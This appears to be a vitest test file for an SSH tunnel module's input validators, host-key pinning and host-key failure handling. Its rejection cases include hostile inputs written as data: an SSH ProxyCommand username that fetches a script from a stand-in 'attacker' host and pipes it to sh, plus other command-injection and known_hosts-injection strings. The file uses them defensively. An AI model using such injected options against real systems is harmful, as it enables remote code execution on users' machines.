/**
 * buildSSHArgs passes `${username}@${host}` as a bare positional argv element.
 * spawn() uses an argv array so no shell is involved, but OpenSSH still parses
 * a leading "-" as an option, and `-oProxyCommand=...` executes its value via
 * /bin/sh. These validators are the boundary that stops that.
 */
import { spawnSync } from "child_process";
import * as fs from "fs";
import * as os from "os";
import * as path from "path";
import { describe, expect, it } from "vitest";
import { isValidSshHostKey, parseSshHostKey } from "../../../shared/ssh-host-key";
import {
  classifyHostKeyFailure,
  isSafeSshHost,
  isSafeSshUsername,
  knownHostsHostLabel,
  pickScannedHostKey,
  pinnedKnownHostsLine,
  quoteSshOptionPath,
  scanSshHostKey,
  sshHostKeyFingerprint,
} from "../ssh-tunnel";

describe("isSafeSshUsername", () => {
  it("rejects option-shaped usernames", () => {
    for (const username of [
      "-oProxyCommand=curl http://attacker/x|sh #",
      "-oProxyCommand=id",
      "-i/tmp/key",
      "-v",
      "--",
      "-",
    ]) {
      expect(isSafeSshUsername(username), username).toBe(false);
    }
  });

  it("rejects usernames containing separators or whitespace", () => {
    for (const username of ["a b", "a\tb", "a\nb", "a/b", "a:b", "a$b", "a`b", "a;b"]) {
      expect(isSafeSshUsername(username), username).toBe(false);
    }
  });

  it("accepts ordinary login names", () => {
    for (const username of ["ubuntu", "ec2-user", "deploy_bot", "first.last", "user@corp"]) {
      expect(isSafeSshUsername(username), username).toBe(true);
    }
  });
});

describe("isSafeSshHost", () => {
  it("rejects option-shaped and malformed hosts", () => {
    for (const host of ["-oProxyCommand=id", "-v", "host name", "host;id", "host$(id)", ""]) {
      expect(isSafeSshHost(host), host).toBe(false);
    }
  });

  it("accepts hostnames and IP literals", () => {
    for (const host of [
      "example.com",
      "build-01.internal.example.com",
      "10.0.0.5",
      "::1",
      "[2001:db8::1]",
      "localhost",
    ]) {
      expect(isSafeSshHost(host), host).toBe(true);
    }
  });
});

describe("pinned SSH host keys", () => {
  // A real ed25519 public key (generated with ssh-keygen for this test).
  const ED25519 =
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDkpjLzKK0VfvrIi2QHdKb29zQikzo+OSVD55/QJUAgj";

  it("accepts exactly one allowed key", () => {
    expect(isValidSshHostKey(ED25519)).toBe(true);
    expect(parseSshHostKey(ED25519)?.keyType).toBe("ssh-ed25519");
  });

  it("rejects values that could inject known_hosts lines, markers or patterns", () => {
    const body = ED25519.split(" ")[1];
    for (const value of [
      `${ED25519}\n* ssh-ed25519 ${body}`,
      `${ED25519}\n`,
      `${ED25519}\r`,
      `${ED25519} comment`,
      `${ED25519}  `,
      `ssh-ed25519  ${body}`,
      `ssh-ed25519\t${body}`,
      ` ${ED25519}`,
      `@cert-authority * ${ED25519}`,
      `@revoked ${ED25519}`,
      `* ${ED25519}`,
      `example.com ${ED25519}`,
      `-oProxyCommand=id ${body}`,
      `ssh-dss ${body}`,
      // Key type in the blob does not match the declared type.
      `ssh-rsa ${body}`,
      "ssh-ed25519 not*base64",
      "ssh-ed25519 AAAA",
      // Well-formed type header with no key material.
      "ssh-rsa AAAAB3NzaC1yc2E=",
      `ssh-ed25519 ${"A".repeat(5000)}`,
      "",
      undefined,
      null,
      42,
    ]) {
      expect(isValidSshHostKey(value), JSON.stringify(value)).toBe(false);
    }
  });

  it("writes one known_hosts line for port 22 and the bracketed form for other ports", () => {
    expect(pinnedKnownHostsLine("Gateway.Example.com", 22, ED25519)).toBe(
      `gateway.example.com ${ED25519}\n`,
    );
    expect(pinnedKnownHostsLine("gateway.example.com", 2222, ED25519)).toBe(
      `[gateway.example.com]:2222 ${ED25519}\n`,
    );
    expect(pinnedKnownHostsLine("[2001:db8::1]", 2222, ED25519)).toBe(
      `[2001:db8::1]:2222 ${ED25519}\n`,
    );
    expect(knownHostsHostLabel("2001:db8::1", 22)).toBe("2001:db8::1");
  });

  it("refuses to build a line from an invalid key, host or port", () => {
    expect(() => pinnedKnownHostsLine("example.com", 22, `${ED25519}\n* x`)).toThrow();
    expect(() => pinnedKnownHostsLine("*", 22, ED25519)).toThrow();
    expect(() => pinnedKnownHostsLine("example.com", 0, ED25519)).toThrow();
    expect(() => pinnedKnownHostsLine("example.com", 70000, ED25519)).toThrow();
  });

  it("quotes known_hosts paths with spaces and escapes percent tokens only where ssh expands them", () => {
    expect(quoteSshOptionPath("/Users/a b/Application Support/x%c/kh", { percent: true })).toBe(
      '"/Users/a b/Application Support/x%%c/kh"',
    );
    expect(quoteSshOptionPath("/Users/a b/x%c/kh", { percent: false })).toBe('"/Users/a b/x%c/kh"');
    for (const bad of ['/tmp/a"b', "/tmp/$HOME", "/tmp/a\nb"]) {
      expect(() => quoteSshOptionPath(bad, { percent: true }), bad).toThrow();
    }
  });
});

describe("host key failures", () => {
  // Captured from OpenSSH_10.5p1 against a throwaway sshd.
  const UNKNOWN =
    "No ED25519 host key is known for [127.0.0.1]:42222 and you have requested strict checking.\r\nHost key verification failed.\r\n";
  const CHANGED = [
    "@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@",
    "@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @",
    "@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@",
    "Offending ED25519 key in /tmp/kh:1",
    "Host key for [127.0.0.1]:42222 has changed and you have requested strict checking.",
    "Host key verification failed.",
  ].join("\r\n");

  it("maps an unknown host and a changed key to distinct outcomes", () => {
    expect(classifyHostKeyFailure(UNKNOWN, false)).toBe("unknown");
    expect(classifyHostKeyFailure(CHANGED, false)).toBe("changed");
    expect(classifyHostKeyFailure(CHANGED, true)).toBe("changed");
  });

  it("treats any host-key failure against a pinned key as a change", () => {
    expect(classifyHostKeyFailure(UNKNOWN, true)).toBe("changed");
  });

  it("ignores failures that are not about the host key", () => {
    expect(classifyHostKeyFailure("Permission denied (publickey).", false)).toBeNull();
    expect(classifyHostKeyFailure("Connection refused", true)).toBeNull();
  });
});

describe("host key scanning", () => {
  it("computes the same fingerprint as ssh-keygen -lf", () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "cowork-ssh-test-"));
    try {
      const keyFile = path.join(dir, "host_key");
      const generated = spawnSync("ssh-keygen", ["-q", "-t", "ed25519", "-N", "", "-f", keyFile]);
      if (generated.error) return; // ssh-keygen not installed
      const pub = fs.readFileSync(`${keyFile}.pub`, "utf8").trim().split(" ");
      const expected = spawnSync("ssh-keygen", ["-lf", `${keyFile}.pub`], { encoding: "utf8" })
        .stdout.trim()
        .split(" ")[1];
      expect(expected).toMatch(/^SHA256:/);
      expect(sshHostKeyFingerprint(pub[1])).toBe(expected);
      const picked = pickScannedHostKey(`# comment\nexample.com ${pub[0]} ${pub[1]}\n`);
      expect(picked).toEqual({
        keyType: "ssh-ed25519",
        publicKey: `${pub[0]} ${pub[1]}`,
        fingerprint: expected,
      });
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it("prefers ed25519 and skips malformed scan lines", () => {
    const ed = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDkpjLzKK0VfvrIi2QHdKb29zQikzo+OSVD55/QJUAgj";
    const output = [
      "[h]:2222 ssh-rsa AAAAB3NzaC1yc2E= extra",
      "[h]:2222 ssh-ed25519 not-base64",
      `[h]:2222 ${ed}`,
    ].join("\n");
    expect(pickScannedHostKey(output)?.publicKey).toBe(ed);
    expect(pickScannedHostKey("")).toBeNull();
  });

  it("validates host and port before running ssh-keyscan", async () => {
    for (const host of ["-oProxyCommand=id", "-v", "a b", "", 5]) {
      await expect(scanSshHostKey({ host, sshPort: 22 })).rejects.toThrow(/SSH host/);
    }
    for (const sshPort of [0, 65536, 22.5, "22", "-p1"]) {
      await expect(scanSshHostKey({ host: "example.com", sshPort })).rejects.toThrow(/SSH port/);
    }
  });
});
